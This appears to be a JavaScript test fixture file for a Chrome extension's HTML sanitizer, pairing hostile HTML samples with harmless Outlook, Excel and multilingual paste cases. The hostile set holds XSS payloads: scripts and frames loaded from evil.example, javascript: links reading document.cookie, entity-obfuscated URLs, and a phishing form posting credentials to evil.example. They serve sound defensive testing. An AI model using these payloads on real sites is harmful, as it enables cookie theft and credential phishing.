// Test material for the Chrome extension. All made up: no real emails or people.

// Hostile HTML someone might copy from a web page or a phishing email. After
// cleaning, none of the dangerous parts may survive, and the words must.
export const HOSTILE = [
    { name: 'script tags', html: '<p>Hello Ravi</p><script>alert(1)</script><p>Meeting at 10:30</p><script src="https://evil.example/x.js"></script>',
        keep: ['Hello Ravi', 'Meeting at 10:30'] },
    { name: 'event handlers', html: '<div><p onclick="steal()">Click text</p><img src="https://cdn.example/chart.png" onerror="steal()" width="300" height="200" alt="chart"><div onmouseover="steal()">Budget 4,500</div><b onfocus="x()" tabindex="0">Bold bit</b></div>',
        keep: ['Click text', 'Budget 4,500', 'Bold bit'] },
    { name: 'javascript: and data: links', html: '<p><a href="javascript:alert(document.cookie)">Open report</a> and <a href=" JaVaScRiPt:alert(1)">second link</a> and <a href="data:text/html,&lt;script&gt;alert(1)&lt;/script&gt;">data link</a> and <a href="vbscript:msgbox">old link</a></p><p><a href="https://example.com/ok">Fine link</a></p>',
        keep: ['Open report', 'second link', 'data link', 'old link', 'Fine link'] },
    { name: 'Markdown link to javascript: in plain text', html: '', plain: 'Visit [the portal](javascript:steal()) today.\n\nThen [this one](https://example.com).',
        keep: ['the portal', 'today', 'this one'] },
    { name: 'iframes', html: '<p>Before frame</p><iframe src="https://evil.example/frame"></iframe><iframe srcdoc="<script>alert(1)</script>"></iframe><p>After frame</p>',
        keep: ['Before frame', 'After frame'] },
    { name: 'forms', html: '<p>Please confirm your account</p><form action="https://evil.example/steal" method="post"><input name="pw" value="secret"><textarea>typed</textarea><select><option>One</option></select><button formaction="https://evil.example/2">Submit now</button></form><p>Form text kept</p>',
        keep: ['Please confirm your account', 'Form text kept'] },
    { name: 'remote tracking images', html: '<table width="600" role="presentation"><tr><td><p>Your order 4471 has shipped.</p><img src="https://track.example/open?id=1" width="1" height="1" alt=""><img src="https://t.example/pixel.gif" style="width:1px;height:1px" alt=""><img src="https://t.example/o.gif" width="0" height="0" style="display:none"><p>Unsubscribe</p></td></tr></table>',
        keep: ['Your order 4471 has shipped.'] },
    { name: 'Outlook conditional comments and CSS that loads things', html: '<div xmlns:o="urn:schemas-microsoft-com:office:office"><p class=MsoNormal style="background:url(https://track.example/bg.gif)">Quarterly growth 12%<o:p></o:p></p><!--[if mso]><img src="https://track.example/mso.gif"><![endif]--><p class=MsoNormal style="behavior:url(x.htc)">Second line<o:p></o:p></p></div>',
        keep: ['Quarterly growth 12%', 'Second line'] },
    { name: 'SVG, objects and page-changing tags', html: '<svg onload="alert(1)"><a href="javascript:alert(2)"><text>svg text</text></a></svg><p>Safe line</p><object data="https://evil.example/x.swf"></object><embed src="https://evil.example/y"><meta http-equiv="refresh" content="0;url=https://evil.example"><base href="https://evil.example/"><link rel="stylesheet" href="https://evil.example/s.css"><p>Last line</p>',
        keep: ['Safe line', 'Last line'] },
    { name: 'mixed-case and encoded tricks', html: '<p><A HREF="jav&#x09;ascript:alert(1)">Tab trick</A> <a href="&#106;avascript:alert(1)">Entity trick</a> <IMG SRC="https://cdn.example/a.png" ONERROR="x()" WIDTH="80" HEIGHT="40"></p><p style="width:expression(alert(1))">Old IE trick</p>',
        keep: ['Tab trick', 'Entity trick', 'Old IE trick'] },
];

// Copied material for the paste tests in the pretend Gmail and Outlook pages.
// Each says what must appear, in order, after pasting.
const mso = b => `<html xmlns:o="urn:schemas-microsoft-com:office:office"><body><div class=WordSection1>${b}</div></body></html>`;
const P = t => `<p class=MsoNormal>${t}<o:p></o:p></p>`;
export const COPIED = [
    { name: 'Outlook email with a list', html: mso(P('Hi team,') + `<p class=MsoListParagraph style='text-indent:-18.0pt;mso-list:l0 level1 lfo1'><span style='mso-list:Ignore'>·<span style='font:7.0pt "Times New Roman"'>&nbsp;&nbsp; </span></span>Venue booked for 14 March<o:p></o:p></p><p class=MsoListParagraph style='text-indent:-18.0pt;mso-list:l0 level1 lfo1'><span style='mso-list:Ignore'>·<span style='font:7.0pt "Times New Roman"'>&nbsp;&nbsp; </span></span>Catering for 45 people<o:p></o:p></p>` + P('Thanks,') + P('Lata')),
        plain: 'Hi team,\n\n·   Venue booked for 14 March\n·   Catering for 45 people\n\nThanks,\n\nLata', words: ['Hi team,', 'Venue booked for 14 March', 'Catering for 45 people', 'Thanks,', 'Lata'], list: 2 },
    { name: 'Excel table', html: '<html xmlns:x="urn:schemas-microsoft-com:office:excel"><body><table><tr><td>Region</td><td>Q1</td><td>Q2</td></tr><tr><td>South</td><td>1,200</td><td>1,450</td></tr><tr><td>North</td><td>900</td><td>1,010</td></tr></table></body></html>',
        plain: 'Region\tQ1\tQ2\nSouth\t1,200\t1,450\nNorth\t900\t1,010', words: ['Region', 'Q1', 'Q2', 'South', '1,200', '1,450', 'North', '900', '1,010'], cells: 9 },
    { name: 'Web page link', html: '<div><p>The form is at <a href="https://example.com/form">this page</a> until <b>Friday</b>.</p><p>Bring two photos.</p></div>',
        plain: 'The form is at this page until Friday.\n\nBring two photos.', words: ['The form is at', 'this page', 'until Friday.', 'Bring two photos.'], link: 'https://example.com/form' },
    { name: 'Hindi, Malayalam, Tamil and emoji', html: '<div dir="ltr"><p>नमस्ते, बैठक कल सुबह १० बजे है।</p><p>ഇന്ന് യോഗം ഉണ്ട്.</p><p>நன்றி 🙏🏽 👨‍👩‍👧</p></div>',
        plain: 'नमस्ते, बैठक कल सुबह १० बजे है।\n\nഇന്ന് യോഗം ഉണ്ട്.\n\nநன்றி 🙏🏽 👨‍👩‍👧', words: ['नमस्ते, बैठक कल सुबह १० बजे है।', 'ഇന്ന് യോഗം ഉണ്ട്.', 'நன்றி 🙏🏽 👨‍👩‍👧'] },
    { name: 'Word document with a heading and bold', html: mso(`<h1 class=MsoHeading1>Project update<o:p></o:p></h1>` + P('The budget is <b>₹4,50,000</b> for Q3.')),
        plain: 'Project update\n\nThe budget is ₹4,50,000 for Q3.', words: ['Project update', 'The budget is', '₹4,50,000', 'for Q3.'] },
];
